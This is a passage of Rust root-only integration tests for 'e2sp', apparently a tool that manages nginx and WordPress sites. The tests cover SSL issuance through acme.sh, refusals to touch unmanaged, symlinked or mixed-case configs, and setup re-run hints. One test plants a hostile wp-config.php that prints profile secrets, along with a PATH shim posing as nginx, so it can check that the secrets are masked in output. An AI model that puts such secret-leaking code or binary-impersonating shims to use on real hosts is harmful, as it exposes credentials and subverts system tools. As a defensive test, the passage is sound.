        let removed = format!("{}.removed", site.acme_conf());
        let conf = std::fs::read_to_string(&removed).unwrap();
        let foreign = conf.replace(
            &webroot_line(CHALLENGE_ROOT),
            &webroot_line("/srv/elsewhere"),
        );
        assert_ne!(conf, foreign, "{conf}");
        std::fs::write(&removed, foreign).unwrap();

        let log = AcmeCallLog::new(&site);
        let stdout = e2sp_ssl_ok(&["spawn", site.0, "--ssl", "--no-wp"], &log, &mut cleanup);
        assert!(stdout.contains("re-issuing"), "{stdout}");
        let calls = log.calls();
        assert!(
            calls.contains("'--issue'") && calls.contains("'--force'"),
            "{calls}"
        );
        assert_renewable_registration(&site, CHALLENGE_ROOT);
    }

    /// `update --ssl` on a site whose domain acme.sh already tracks with a
    /// valid cert reuses it: no "re-issuing", no `--issue` call.
    #[test]
    #[ignore]
    fn test_ssl_update_reuses_healthy_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_update_reuses_healthy_registration_as_root") {
            return;
        }
        let site = SslTestSite("ssl-update-healthy.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_static_http_site(&site, &mut cleanup);
        // Healthy registration made outside e2sp (nginx serves the webroot).
        let issued = std::process::Command::new("acme.sh")
            .args(["--issue", "-d", site.0, "--webroot", &site.root()])
            .args(["--server", "letsencrypt"])
            .output()
            .unwrap();
        assert!(
            issued.status.success(),
            "{}",
            String::from_utf8_lossy(&issued.stderr)
        );

        let log = AcmeCallLog::new(&site);
        let stdout = e2sp_ssl_ok(&["update", site.0, "--ssl"], &log, &mut cleanup);
        assert!(stdout.contains("skipping issuance"), "{stdout}");
        assert!(!stdout.contains("re-issuing"), "{stdout}");
        let calls = log.calls();
        assert!(!calls.contains("'--issue'"), "{calls}");
        assert_renewable_registration(&site, CHALLENGE_ROOT);
        let response = https_get(&site, 200);
        assert!(response.contains(STATIC_INDEX_MARKER), "{response}");
    }

    /// A failed `update --ssl` keeps a registration that predates it (here a
    /// leftover failed issuance) and says acme.sh still tracks it.
    #[test]
    #[ignore]
    fn test_ssl_update_failure_keeps_pre_existing_registration_as_root() {
        let _root = root_test_lock();
        if !fake_acme_or_skip("test_ssl_update_failure_keeps_pre_existing_registration_as_root") {
            return;
        }
        let site = SslTestSite("ssl-update-keep.e2sp.test");
        site.assert_fresh();
        let mut cleanup = SslCleanup {
            site: SslTestSite(site.0),
            delete_site: false,
        };
        spawn_static_http_site(&site, &mut cleanup);
        // Register the domain outside e2sp: an issuance that fails after
        // acme.sh saved the domain conf (like acme.sh 3.x).
        std::process::Command::new("acme.sh")
            .args(["--issue", "-d", site.0, "--webroot", &site.root()])
            .args(["--server", "letsencrypt"])
            .env(FAKE_ACME_FAIL_ENV, "issue")
            .output()
            .unwrap();
        assert!(std::path::Path::new(&site.acme_conf()).is_file());

        let stderr = failed_ssl_update(&site);
        assert!(stderr.contains("acme.sh still tracks"), "{stderr}");
        assert!(std::path::Path::new(&site.acme_conf()).is_file());
    }

    // ===== END P6.5 =====

    // ===== BEGIN P6.6: managed-marker guard for delete/deactivate/activate =====
    // Root-only `#[ignore]` tests (e2e image or a disposable QA VM), reusing
    // the P6.4 helpers. Each uses its own `guard-*.e2sp.test` domain, refuses
    // to start if any state of it exists, and removes only what it created.

    /// Hand-written config content: valid nginx, no e2sp marker, no server
    /// block (so it never conflicts with the managed site's `server_name`).
    const HAND_WRITTEN_CONF: &str = "# Hand-written config (e2sp test fixture, no e2sp markers).\n";

    /// Removes a test-made file on drop (also after a panic). Declare it
    /// after the [`LifecycleCleanup`] so it is dropped first: `e2sp delete`
    /// refuses while a hand-written config exists.
    struct RemoveOnDrop(String);

    impl Drop for RemoveOnDrop {
        /// Removes the file (best effort, reported).
        fn drop(&mut self) {
            remove_test_path(&self.0);
        }
    }

    /// Reads `path`'s bytes (`None` if it does not exist).
    fn file_bytes(path: &str) -> Option<Vec<u8>> {
        std::fs::read(path).ok()
    }

    /// A hand-written `<site>.conf.deactivated` alone (unmanaged): `activate`
    /// and `delete` refuse it and `update` calls it unmanaged (not
    /// "deactivated"), all leaving config, files, SSL dir and DB untouched;
    /// `deactivate` has nothing to do (exit 0, untouched).
    #[test]
    #[ignore]
    fn test_guard_unmanaged_deactivated_config_untouched_as_root() {
        let _root = root_test_lock();
        let fixture = HandWrittenSite::create("guard-hand.e2sp.test");
        let site = fixture.0.0;
        fixture.rename("", ".deactivated");
        let before = fixture.state();
        assert!(before.conf.is_none() && before.deactivated_conf.is_some());

        for args in [
            &["activate", site][..],
            &["delete", site],
            &["delete", site, "--force"],
        ] {
            assert_refuses_unmanaged(args);
            assert_eq!(fixture.state(), before, "after {args:?}");
        }
        assert_refuses_unmanaged(&["update", site, "--wp"]);
        assert_eq!(fixture.state(), before, "after update --wp");
        let out = e2sp_ok(&["deactivate", site]);
        assert!(out.contains("Nothing to deactivate"), "{out}");
        assert_eq!(fixture.state(), before, "after deactivate");
    }

    /// A managed deactivated site plus a hand-written `<site>.conf`:
    /// `activate` refuses (it would overwrite the hand-written file),
    /// `deactivate` and `delete` refuse the unmanaged `.conf`; both configs
    /// and the site dir are untouched. Once the hand-written file is gone,
    /// `delete` removes everything, the deactivated config included.
    #[test]
    #[ignore]
    fn test_guard_managed_and_hand_written_pair_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("guard-pair.e2sp.test");
        let site = life.site.0;
        let conf = life.site.conf();
        life.spawn(&["--no-wp"]);
        e2sp_ok(&["deactivate", site]);
        std::fs::write(&conf, HAND_WRITTEN_CONF).unwrap();
        let hand = RemoveOnDrop(conf.clone());
        let managed = file_bytes(&life.deactivated_conf());
        let root_tree = tree_listing(&life.site.root());
        let unchanged = |what: &str| {
            assert_eq!(
                file_bytes(&conf).as_deref(),
                Some(HAND_WRITTEN_CONF.as_bytes()),
                "{what}"
            );
            assert_eq!(file_bytes(&life.deactivated_conf()), managed, "{what}");
            assert_eq!(tree_listing(&life.site.root()), root_tree, "{what}");
        };

        let stderr = e2sp_refused(&["activate", site]);
        assert!(stderr.contains("has both"), "{stderr}");
        unchanged("after activate");
        for args in [
            &["deactivate", site][..],
            &["delete", site],
            &["delete", site, "--force"],
        ] {
            assert_refuses_unmanaged(args);
            unchanged(&format!("after {args:?}"));
        }

        drop(hand);
        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// Both configs managed (a copy of `<site>.conf` as
    /// `<site>.conf.deactivated`): `deactivate` and `activate` refuse to
    /// overwrite the other file (both unchanged); `delete` removes both.
    #[test]
    #[ignore]
    fn test_guard_delete_removes_both_managed_configs_as_root() {
        let _root = root_test_lock();
        let mut life = LifecycleCleanup::fresh("guard-both.e2sp.test");
        let site = life.site.0;
        let conf = life.site.conf();
        life.spawn(&["--no-wp"]);
        std::fs::copy(&conf, life.deactivated_conf()).unwrap();
        let bytes = file_bytes(&conf);
        assert!(bytes.is_some());

        // Uppercase proves the name is lowercased before any path is built.
        let upper = site.to_ascii_uppercase();
        for args in [["deactivate", upper.as_str()], ["activate", site]] {
            let stderr = e2sp_refused(&args);
            assert!(stderr.contains("has both"), "{args:?}: {stderr}");
            assert_eq!(file_bytes(&conf), bytes, "after {args:?}");
            assert_eq!(
                file_bytes(&life.deactivated_conf()),
                bytes,
                "after {args:?}"
            );
        }
        assert_serves_static_index(site);

        life.delete();
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
    }

    /// The auditor's I1 repro: a hand-written site served by a config with
    /// another name (`<site>-custom.conf`) plus e2sp-named site dir, SSL dir
    /// and DB. `delete` has no e2sp config to trust: it refuses, lists the
    /// leftovers and changes nothing (site still served). While the custom
    /// config uses the site dir (its `root`), `delete --force` refuses too
    /// (P6.9). Once it no longer does, `delete --force` removes the
    /// leftovers but never the custom config; a further `delete` finds
    /// nothing (exit 0).
    #[test]
    #[ignore]
    fn test_guard_no_config_leftovers_refused_then_forced_as_root() {
        let _root = root_test_lock();
        let fixture = HandWrittenSite::create("guard-left.e2sp.test");
        let site = fixture.0.0;
        let custom = format!(
            "{}/guard-left-custom.conf",
            std::path::Path::new(&fixture.0.conf())
                .parent()
                .unwrap()
                .display()
        );
        assert!(!std::path::Path::new(&custom).exists(), "{custom} exists");
        std::fs::rename(fixture.0.conf(), &custom).unwrap();
        let custom_guard = RemoveOnDrop(custom.clone());
        let custom_bytes = file_bytes(&custom);
        assert!(
            std::process::Command::new("nginx")
                .args(["-s", "reload"])
                .status()
                .unwrap()
                .success()
        );
        let served = |what: &str| {
            http_until(site, what, |status, response| {
                status == 200 && response.contains("hand-written site")
            });
        };
        served("served the hand-written site");
        let before = fixture.state();

        let stderr = e2sp_refused(&["delete", site]);
        for expected in [
            "does not exist",
            "site directory",
            "SSL directory",
            "database",
            "--force",
        ] {
            assert!(stderr.contains(expected), "{expected}: {stderr}");
        }
        assert_eq!(fixture.state(), before, "after delete");
        assert_eq!(file_bytes(&custom), custom_bytes);
        served("still served after the refused delete");

        // P6.9: the custom config's `root` is the e2sp-named site dir.
        let stderr = e2sp_refused(&["delete", site, "--force"]);
        assert!(
            stderr.contains(&format!("{} is used by {custom}", fixture.0.root())),
            "{stderr}"
        );
        assert_eq!(fixture.state(), before, "after the refused delete --force");
        assert_eq!(file_bytes(&custom), custom_bytes);
        served("still served after the refused delete --force");

        // Test-made: serve the same text without using the site dir.
        let custom_conf = format!(
            "server {{\n    listen 80;\n    server_name {site};\n    return 200 \"hand-written site\\n\";\n}}\n"
        );
        std::fs::write(&custom, custom_conf).unwrap();
        let custom_bytes = file_bytes(&custom);
        assert!(
            std::process::Command::new("nginx")
                .args(["-s", "reload"])
                .status()
                .unwrap()
                .success()
        );
        served("served without the site dir");

        e2sp_ok(&["delete", site, "--force"]);
        let after = fixture.state();
        assert_eq!((&after.index, &after.tables), (&None, &None));
        assert!(
            after.root_tree.is_empty() && after.ssl_tree.is_empty(),
            "{after:?}"
        );
        assert_eq!(file_bytes(&custom), custom_bytes, "custom config touched");
        let out = e2sp_ok(&["delete", site]);
        assert!(out.contains("nothing to delete"), "{out}");
        drop(custom_guard);
    }

    /// Symlinks to site A's managed config are not trusted: a `<b>.conf`
    /// link is refused by `delete` (with and without `--force`),
    /// `deactivate` and `update`; a `<c>.conf.deactivated` link by
    /// `activate` and `delete` (with and without `--force`). The links, A's
    /// config bytes and A's service stay untouched.
    #[test]
    #[ignore]
    fn test_guard_symlinked_config_refused_as_root() {
        let _root = root_test_lock();
        let link_b = SslTestSite("guard-link-b.e2sp.test");
        let link_c = SslTestSite("guard-link-c.e2sp.test");
        link_b.assert_fresh();
        link_c.assert_fresh();
        let mut life = LifecycleCleanup::fresh("guard-link-a.e2sp.test");
        life.spawn(&["--no-wp"]);
        let link_c_conf = format!("{}.deactivated", link_c.conf());
        std::os::unix::fs::symlink(life.site.conf(), link_b.conf()).unwrap();
        let b_guard = RemoveOnDrop(link_b.conf());
        std::os::unix::fs::symlink(life.site.conf(), &link_c_conf).unwrap();
        let c_guard = RemoveOnDrop(link_c_conf.clone());
        let a_bytes = file_bytes(&life.site.conf());
        let untouched = |args: &[&str]| {
            for link in [link_b.conf(), link_c_conf.clone()] {
                let target = std::fs::read_link(&link).unwrap();
                assert_eq!(target, std::path::Path::new(&life.site.conf()), "{args:?}");
            }
            assert_eq!(file_bytes(&life.site.conf()), a_bytes, "{args:?}");
        };

        for args in [
            &["delete", link_b.0][..],
            &["delete", link_b.0, "--force"],
            &["deactivate", link_b.0],
            &["update", link_b.0, "--wp"],
            &["activate", link_c.0],
            &["delete", link_c.0],
            &["delete", link_c.0, "--force"],
        ] {
            assert_refuses_unmanaged(args);
            untouched(args);
        }
        assert!(!std::path::Path::new(&format!("{}.deactivated", link_b.conf())).exists());
        assert!(!std::path::Path::new(&link_c.conf()).exists());
        assert_serves_static_index(life.site.0);
        for (site, state) in [(link_b.0, "active"), (link_c.0, "deactivated")] {
            assert_eq!(
                list_line(site).as_deref(),
                Some(format!("{site} - ({state}) - not managed by e2sp (symlink)").as_str())
            );
        }
        drop((b_guard, c_guard));
    }

    /// `list` shows a dangling symlink and a symlink to a directory as
    /// unmanaged `(symlink)` rows instead of failing or hiding them. Both
    /// are `.conf.deactivated`, so nginx never loads them.
    #[test]
    #[ignore]
    fn test_list_shows_broken_symlinked_configs_as_root() {
        let _root = root_test_lock();
        let dangling = SslTestSite("list-dangling.e2sp.test");
        let to_dir = SslTestSite("list-dir.e2sp.test");
        dangling.assert_fresh();
        to_dir.assert_fresh();
        let target_dir = tempfile::TempDir::new().unwrap();
        let missing = target_dir.path().join("missing");
        let links = [(&dangling, missing.as_path()), (&to_dir, target_dir.path())];
        let mut guards = Vec::new();
        for (site, target) in links {
            let link = format!("{}.deactivated", site.conf());
            std::os::unix::fs::symlink(target, &link).unwrap();
            guards.push(RemoveOnDrop(link));
        }
        for (site, _) in links {
            assert_eq!(
                list_line(site.0).as_deref(),
                Some(
                    format!("{} - (deactivated) - not managed by e2sp (symlink)", site.0).as_str()
                )
            );
        }
        drop(guards);
    }

    /// `guard-col-a` and `guard.col.a` map to the same database
    /// (`wp_guard_col_a_e2sp_test`, owned by the managed `guard-col-a`, a
    /// WordPress site: a static one would not own a database since P6.9):
    /// a WordPress `spawn` of the other name is refused before any change;
    /// `delete` of the unconfigured name (with or without `--force`) has
    /// nothing of its own to delete (exit 0) and only notes the DB as used
    /// by `guard-col-a`; `update --wp` of a static `guard.col.a` is refused
    /// before any change; its managed `delete` never drops the DB; deleting
    /// `guard-col-a` (now the only site with that DB name) does.
    #[test]
    #[ignore]
    fn test_guard_shared_database_name_as_root() {
        let _root = root_test_lock();
        let mut owner = LifecycleCleanup::fresh("guard-col-a.e2sp.test");
        let mut other = LifecycleCleanup::fresh("guard.col.a.e2sp.test");
        let db = owner.site.db_name();
        assert_eq!(db, other.site.db_name());
        owner.spawn(&["--no-wp"]);
        // Test-made WordPress marker: e2sp writes wp-config.php for every WP site.
        std::fs::write(format!("{}/wp-config.php", owner.site.root()), "<?php\n").unwrap();
        assert!(sql_exec(&format!(
            "CREATE DATABASE `{db}`; CREATE TABLE `{db}`.`owned` (id INT)"
        )));
        let tables = database_tables(&db);
        let db_intact = |what: &str| assert_eq!(database_tables(&db), tables, "{what}");

        let stderr = e2sp_refused(&["spawn", other.site.0]);
        assert!(
            stderr.contains("belongs to site 'guard-col-a.e2sp.test'"),
            "{stderr}"
        );
        assert!(!std::path::Path::new(&other.site.conf()).exists());
        assert!(!std::path::Path::new(&other.site.root()).exists());
        db_intact("after spawn");

        for args in [
            &["delete", other.site.0][..],
            &["delete", other.site.0, "--force"],
        ] {
            let out = e2sp_ok(args);
            assert!(out.contains("does not exist; nothing to delete"), "{out}");
            assert!(
                out.contains(
                    "Note: database wp_guard_col_a_e2sp_test is used by site guard-col-a.e2sp.test"
                ),
                "{out}"
            );
            db_intact(&format!("after {args:?}"));
        }

        other.spawn(&["--no-wp"]);
        let root_tree = tree_listing(&other.site.root());
        let stderr = e2sp_refused(&["update", other.site.0, "--wp"]);
        assert!(
            stderr.contains("Cannot add WordPress to site 'guard.col.a.e2sp.test'"),
            "{stderr}"
        );
        assert!(
            stderr.contains("belongs to site 'guard-col-a.e2sp.test'"),
            "{stderr}"
        );
        assert_eq!(tree_listing(&other.site.root()), root_tree, "update --wp");
        db_intact("after update --wp");

        let out = e2sp_ok(&["delete", other.site.0]);
        other.delete_site = false;
        assert!(out.contains("not dropped"), "{out}");
        db_intact("after the managed delete of the other site");

        owner.delete();
        assert!(!database_exists(&db));
    }

    /// A legacy mixed-case site (`Guard-Leg.e2sp.test.conf`, managed marker,
    /// plus its dir) is never acted on through the lowercased name: `spawn`
    /// (WP or static) refuses before creating anything, and `delete` with
    /// and without `--force`, `deactivate`, `activate` and `update` (P6.9)
    /// refuse with a letter-case hint; config and dir stay untouched.
    #[test]
    #[ignore]
    fn test_guard_legacy_mixed_case_site_refused_as_root() {
        let _root = root_test_lock();
        let lower = SslTestSite("guard-leg.e2sp.test");
        lower.assert_fresh();
        let conf = lower.conf().replace("guard-leg", "Guard-Leg");
        let root = lower.root().replace("guard-leg", "Guard-Leg");
        for path in [&conf, &root] {
            assert!(std::fs::symlink_metadata(path).is_err(), "{path} exists");
        }
        let content = "# ######E2SP-HTTP-CONFIGURATION######\n";
        std::fs::write(&conf, content).unwrap();
        let conf_guard = RemoveOnDrop(conf.clone());
        std::fs::create_dir(&root).unwrap();
        let root_guard = RemoveOnDrop(root.clone());
        let root_tree = tree_listing(&root);

        for args in [&["spawn", lower.0][..], &["spawn", lower.0, "--no-wp"]] {
            let stderr = e2sp_refused(args);
            assert!(stderr.contains("Cannot create site"), "{args:?}: {stderr}");
            assert!(stderr.contains("differs only in letter case"), "{stderr}");
            assert!(std::fs::symlink_metadata(lower.conf()).is_err(), "{args:?}");
            assert!(std::fs::symlink_metadata(lower.root()).is_err(), "{args:?}");
            assert_eq!(file_bytes(&conf).as_deref(), Some(content.as_bytes()));
        }
        for args in [
            &["delete", lower.0][..],
            &["delete", lower.0, "--force"],
            &["deactivate", lower.0],
            &["activate", lower.0],
            &["update", lower.0, "--wp"],
            &["update", lower.0, "--php", "8.5"],
        ] {
            let stderr = e2sp_refused(args);
            assert!(
                stderr.contains("differs only in letter case"),
                "{args:?}: {stderr}"
            );
            assert!(stderr.contains("Guard-Leg.e2sp.test"), "{stderr}");
            assert_eq!(file_bytes(&conf).as_deref(), Some(content.as_bytes()));
            assert_eq!(tree_listing(&root), root_tree, "{args:?}");
        }
        drop((conf_guard, root_guard));
    }

    /// On a host without acme.sh (only needed for `--ssl`), `delete` still
    /// works: a static site is deleted with exit 0 and leaves nothing, and a
    /// name that never existed exits 0 ("nothing to delete"). acme.sh is
    /// hidden by running e2sp with a `PATH` without `/usr/local/bin` (where
    /// the image installs the fake); e2sp's fallback [`ACME_FALLBACK`] must
    /// be absent too. In the image both must hold; elsewhere the test skips.
    #[test]
    #[ignore]
    fn test_guard_delete_without_acme_sh_as_root() {
        let _root = root_test_lock();
        const NO_ACME_PATH: &str = "/usr/sbin:/usr/bin:/sbin:/bin";
        let on_path = std::process::Command::new("sh")
            .args(["-c", "command -v acme.sh"])
            .env("PATH", NO_ACME_PATH)
            .output()
            .unwrap()
            .status
            .success();
        let at_fallback = std::fs::symlink_metadata(ACME_FALLBACK).is_ok();
        if in_e2e_image() {
            assert!(!on_path, "acme.sh still on {NO_ACME_PATH}");
            assert!(!at_fallback, "{ACME_FALLBACK} exists");
        } else if on_path || at_fallback {
            print_skip(
                "test_guard_delete_without_acme_sh_as_root",
                &format!("acme.sh is on {NO_ACME_PATH} or at {ACME_FALLBACK}"),
            );
            return;
        }
        let never = SslTestSite("guard-never.e2sp.test");
        never.assert_fresh();
        let mut life = LifecycleCleanup::fresh("guard-noacme.e2sp.test");
        life.spawn(&["--no-wp"]);

        let delete = |site: &str| {
            let out = cmd!()
                .args(["delete", site])
                .env("PATH", NO_ACME_PATH)
                .output()
                .unwrap();
            let text = format!(
                "{}{}",
                String::from_utf8_lossy(&out.stdout),
                String::from_utf8_lossy(&out.stderr)
            );
            assert!(out.status.success(), "delete {site}:\n{text}");
            text
        };
        let out = delete(life.site.0);
        life.delete_site = false;
        assert!(!out.contains("failed"), "{out}");
        assert_eq!(life.site.site_leftovers(), Vec::<String>::new());
        let out = delete(never.0);
        assert!(out.contains("does not exist; nothing to delete"), "{out}");
    }

    // ===== END P6.6 =====

    // ===== BEGIN P6.7: --setup with --ssl, re-run hints, setup rollback =====
    // Uses the P6.3 (`SslTestSite`, `SslCleanup`, fake acme), P6.4
    // (`ConfigFileGuard`, `e2e_image_or_skip`, `wp_as_web_user`) helpers.
    // Container only: every test needs the fake acme.sh; those that write
    // /etc/e2sp/config.toml also need `E2SP_E2E=1`. Domains `x67-*.e2sp.test`,
    // refused if any of their state exists; guards remove only what the test
    // made. Each downloads wordpress.org.

    /// Profile password and custom option value of [`X67_PROFILE_TOML`]:
    /// neither may ever appear in e2sp's output.
    const X67_SECRETS: [&str; 2] = ["X67-Secret-Pass-2026", "X67-LICENSE-VALUE-123"];

    /// `x67secret` (profile password + a secret custom option) and
    /// `x67badlocale` (same secrets, plus a locale WordPress cannot install,
    /// so setup fails after `core install`).
    const X67_PROFILE_TOML: &str = r#"[profiles.x67secret]
admin_password = "X67-Secret-Pass-2026"

[profiles.x67secret.options]
x67_license = "X67-LICENSE-VALUE-123"

[profiles.x67badlocale]
admin_password = "X67-Secret-Pass-2026"
locale = "zz_ZZ"

[profiles.x67badlocale.options]
x67_license = "X67-LICENSE-VALUE-123"
"#;

    /// Returns `true` when the test may run: acme.sh is the fake and, if
    /// `writes_config`, this is the e2e image (else a visible `SKIPPED`).
    fn x67_may_run(test: &str, writes_config: bool) -> bool {
        fake_acme_or_skip(test)
            && (!writes_config || e2e_image_or_skip(test, &format!("writes {E2SP_CONFIG_FILE}")))
    }

    /// Guard for a fresh `domain` (panics if any of its state exists).
    fn x67_guard(domain: &'static str) -> SslCleanup {
        let site = SslTestSite(domain);
        site.assert_fresh();
        SslCleanup {
            site,
            delete_site: false,
        }
    }

    /// Runs `e2sp <args>`; arms `cleanup` if it was a successful spawn.
    /// Returns (exit code, stdout, stderr).
    fn x67_run(cleanup: &mut SslCleanup, args: &[&str]) -> (Option<i32>, String, String) {
        let out = cmd!().args(args).output().unwrap();
        if args.first() == Some(&"spawn") {
            cleanup.delete_site |= out.status.success();
        }
        (
            out.status.code(),
            String::from_utf8_lossy(&out.stdout).into_owned(),
            String::from_utf8_lossy(&out.stderr).into_owned(),
        )
    }

    /// Like [`x67_run`], asserting success; returns stdout.
    fn x67_ok(cleanup: &mut SslCleanup, args: &[&str]) -> String {
        let (code, stdout, stderr) = x67_run(cleanup, args);
        assert_eq!(code, Some(0), "e2sp {args:?}:\n{stdout}{stderr}");
        stdout
    }

    /// Panics (without echoing the output) if any [`X67_SECRETS`] value is
    /// in `output`.
    fn assert_no_secret(output: &str) {
        for secret in X67_SECRETS {
            assert!(!output.contains(secret), "e2sp printed a profile secret");
        }
    }

    /// `wp option get <name>` on the site, as the web user.
    fn x67_option(site: &SslTestSite, name: &str) -> String {
        let out = wp_as_web_user(&site.root(), &["option", "get", name]);
        assert!(
            out.status.success(),
            "wp option get {name}: {}",
            String::from_utf8_lossy(&out.stderr)
        );
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    }

    /// Asserts WordPress is installed with `https://<site>` (D13) and the
    /// setup summary in `stdout` printed the https login.
    fn assert_https_install(site: &SslTestSite, stdout: &str) {
        let url = format!("https://{}", site.0);
        assert!(
            stdout.contains(&format!("Login:    {url}/wp-admin")),
            "{stdout}"
        );
        assert_eq!(x67_option(site, "siteurl"), url);
        assert_eq!(x67_option(site, "home"), url);
    }

    /// The command after `Fix the cause, then run: ` in `stderr`, as e2sp
    /// args (without `sudo e2sp`).
    fn printed_rerun_args(stderr: &str) -> Vec<String> {
        let line = stderr
            .lines()
            .find_map(|l| l.split_once("Fix the cause, then run: "))
            .map(|(_, command)| command.to_string())
            .unwrap_or_else(|| panic!("no re-run command in:\n{stderr}"));
        let args = line
            .strip_prefix("sudo e2sp ")
            .unwrap_or_else(|| panic!("unexpected command: {line}"));
        args.split_whitespace().map(str::to_string).collect()
    }

    /// `spawn --setup --ssl` installs WordPress with an https site URL and
    /// prints the https login; the site answers over HTTPS.
    #[test]
    #[ignore]
    fn test_x67_spawn_setup_ssl_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_spawn_setup_ssl_as_root", false) {
            return;
        }
        let site = "x67-spawn-ssl.e2sp.test";
        let mut cleanup = x67_guard(site);
        let stdout = x67_ok(&mut cleanup, &["spawn", site, "--setup", "--ssl"]);
        assert_ssl_installed(&cleanup.site);
        assert_https_install(&cleanup.site, &stdout);
        https_get(&cleanup.site, 200);
    }

    /// `update --ssl --setup` on a not-installed WordPress site, and
    /// `update --wp --ssl --setup` on a static one, install with https
    /// because `--ssl` succeeded in the same run (D13). The second uses a
    /// profile with a password and a secret option: both are applied and
    /// never printed.
    #[test]
    #[ignore]
    fn test_x67_update_ssl_setup_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_update_ssl_setup_as_root", true) {
            return;
        }
        let (wp_site, static_site) = ("x67-update-ssl.e2sp.test", "x67-update-wp-ssl.e2sp.test");
        let mut wp = x67_guard(wp_site);
        let mut stat = x67_guard(static_site);
        let _config = ConfigFileGuard::install(X67_PROFILE_TOML);

        x67_ok(&mut wp, &["spawn", wp_site]);
        let stdout = x67_ok(&mut wp, &["update", wp_site, "--ssl", "--setup"]);
        assert_ssl_installed(&wp.site);
        assert_https_install(&wp.site, &stdout);

        x67_ok(&mut stat, &["spawn", static_site, "--no-wp"]);
        let args = [
            "update",
            static_site,
            "--wp",
            "--ssl",
            "--setup",
            "--profile",
            "x67secret",
        ];
        let (code, stdout, stderr) = x67_run(&mut stat, &args);
        assert_no_secret(&stdout);
        assert_no_secret(&stderr);
        assert_eq!(code, Some(0), "{stdout}{stderr}");
        assert!(
            stdout.contains("Password: from profile 'x67secret'"),
            "{stdout}"
        );
        assert_ssl_installed(&stat.site);
        assert_https_install(&stat.site, &stdout);
        assert_eq!(x67_option(&stat.site, "x67_license"), X67_SECRETS[1]);
    }

    /// Code of the site that knows the secrets of the profile prints them when
    /// WP-CLI asks whether WordPress is installed: before the steps, and again
    /// right before the setup.
    #[test]
    #[ignore]
    fn test_x67_installed_check_never_shows_a_secret_as_root() {
        let _root = root_test_lock();
        if !x67_may_run(
            "test_x67_installed_check_never_shows_a_secret_as_root",
            true,
        ) {
            return;
        }
        let _config = ConfigFileGuard::install(X67_PROFILE_TOML);
        let mut cleanup = x67_guard("x67-leak.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site]);
        let wp_config = format!("{}/wp-config.php", cleanup.site.root());
        // WP-CLI refuses a config without the last line.
        let config =
            |code: &str| format!("<?php\n{code}\nrequire_once ABSPATH . 'wp-settings.php';\n");
        let [password, licence] = X67_SECRETS;
        let leak = config(&format!(
            "fwrite(STDERR, 'Error: leak {password} {licence} end'); exit(255);"
        ));
        let assert_masked = |out: std::process::Output| {
            let stderr = String::from_utf8_lossy(&out.stderr);
            assert_no_secret(&stderr);
            assert_eq!(out.status.code(), Some(1), "{stderr}");
            let question = "cannot tell whether WordPress is installed";
            assert!(stderr.contains(question), "{stderr}");
            assert!(stderr.contains("leak *** *** end"), "{stderr}");
        };
        let update = ["update", site, "--setup", "--profile", "x67secret"];

        std::fs::write(&wp_config, &leak).unwrap();
        assert_masked(cmd!().args(update).output().unwrap());

        // "Not installed" at first; the reload between the two checks changes it.
        std::fs::write(&wp_config, config("exit(1);")).unwrap();
        let hostile = tempfile::NamedTempFile::new().unwrap();
        std::fs::write(hostile.path(), &leak).unwrap();
        let swap = format!(
            "[ \"$1\" != -s ] || cat '{}' > '{wp_config}'\nexec /usr/sbin/nginx \"$@\"",
            hostile.path().display()
        );
        let (_dir, path) = urls_path_shim("nginx", &swap);
        assert_masked(cmd!().args(update).env("PATH", path).output().unwrap());
    }

    /// `update --wp --ssl --setup` on a WordPress site that already serves
    /// HTTPS: `--ssl` is a no-op, `--wp` is refused (already present), nothing
    /// changes, and the printed re-run drops both flags (with a note for each
    /// refused one: `--ssl` too once its block is disabled). Running it as printed installs WordPress with https.
    #[test]
    #[ignore]
    fn test_x67_rerun_hint_omits_present_features_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_rerun_hint_omits_present_features_as_root", false) {
            return;
        }
        let mut cleanup = x67_guard("x67-present.e2sp.test");
        let site = cleanup.site.0;
        x67_ok(&mut cleanup, &["spawn", site, "--ssl"]);
        let conf = std::fs::read_to_string(cleanup.site.conf()).unwrap();

        let (code, stdout, stderr) =
            x67_run(&mut cleanup, &["update", site, "--wp", "--ssl", "--setup"]);
        assert_eq!(code, Some(1), "{stdout}{stderr}");
        assert!(stderr.contains("✗ setup skipped"), "{stderr}");
        assert!(
            stderr.contains("--wp is not repeated: the site already has a wp-config.php."),
            "{stderr}"
        );
        assert!(
            stdout.contains("SSL is already enabled for site"),
            "{stdout}"
        );
        assert!(!stderr.contains("SSL seems to already exist"), "{stderr}");
        let rerun = printed_rerun_args(&stderr);
        assert_eq!(rerun, ["update", site, "--setup"]);
        assert_eq!(std::fs::read_to_string(cleanup.site.conf()).unwrap(), conf);

        // A disabled block makes `--ssl` refuse: a note for both flags.
        disable_https_block(&cleanup.site);
        let (code, _, stderr) =
            x67_run(&mut cleanup, &["update", site, "--wp", "--ssl", "--setup"]);
        assert_eq!(code, Some(1), "{stderr}");
        for note in [
            "--wp is not repeated: the site already has a wp-config.php.",
            "--ssl is not repeated: the site already has an HTTPS block.",
        ] {
            assert!(stderr.contains(note), "{stderr}");
        }
        assert_eq!(printed_rerun_args(&stderr), rerun);
        std::fs::write(cleanup.site.conf(), &conf).unwrap();
        reload_nginx_checked();

        let rerun: Vec<&str> = rerun.iter().map(String::as_str).collect();
        let stdout = x67_ok(&mut cleanup, &rerun);
        assert_https_install(&cleanup.site, &stdout);
    }

    /// The remedy printed after a restore of the pre-update config: the
    /// restore drops the HTTPS block but keeps the certificates, so
    /// `update --ssl --setup` refuses (naming the directory) until they are
    /// removed, then succeeds with https. Simulates the state a restore
    /// leaves: the pre-update config on disk and live, certificates and
    /// acme.sh registration kept. (`finish_update` never reloads after a
    /// restore, as Nginx still runs the old config; here the successful
    /// `update --ssl` had already reloaded, so the test reloads back.)
    #[test]
    #[ignore]
    fn test_x67_restored_ssl_rerun_as_root() {
        let _root = root_test_lock();
        if !x67_may_run("test_x67_restored_ssl_rerun_as_root", false) {
            return;
        }
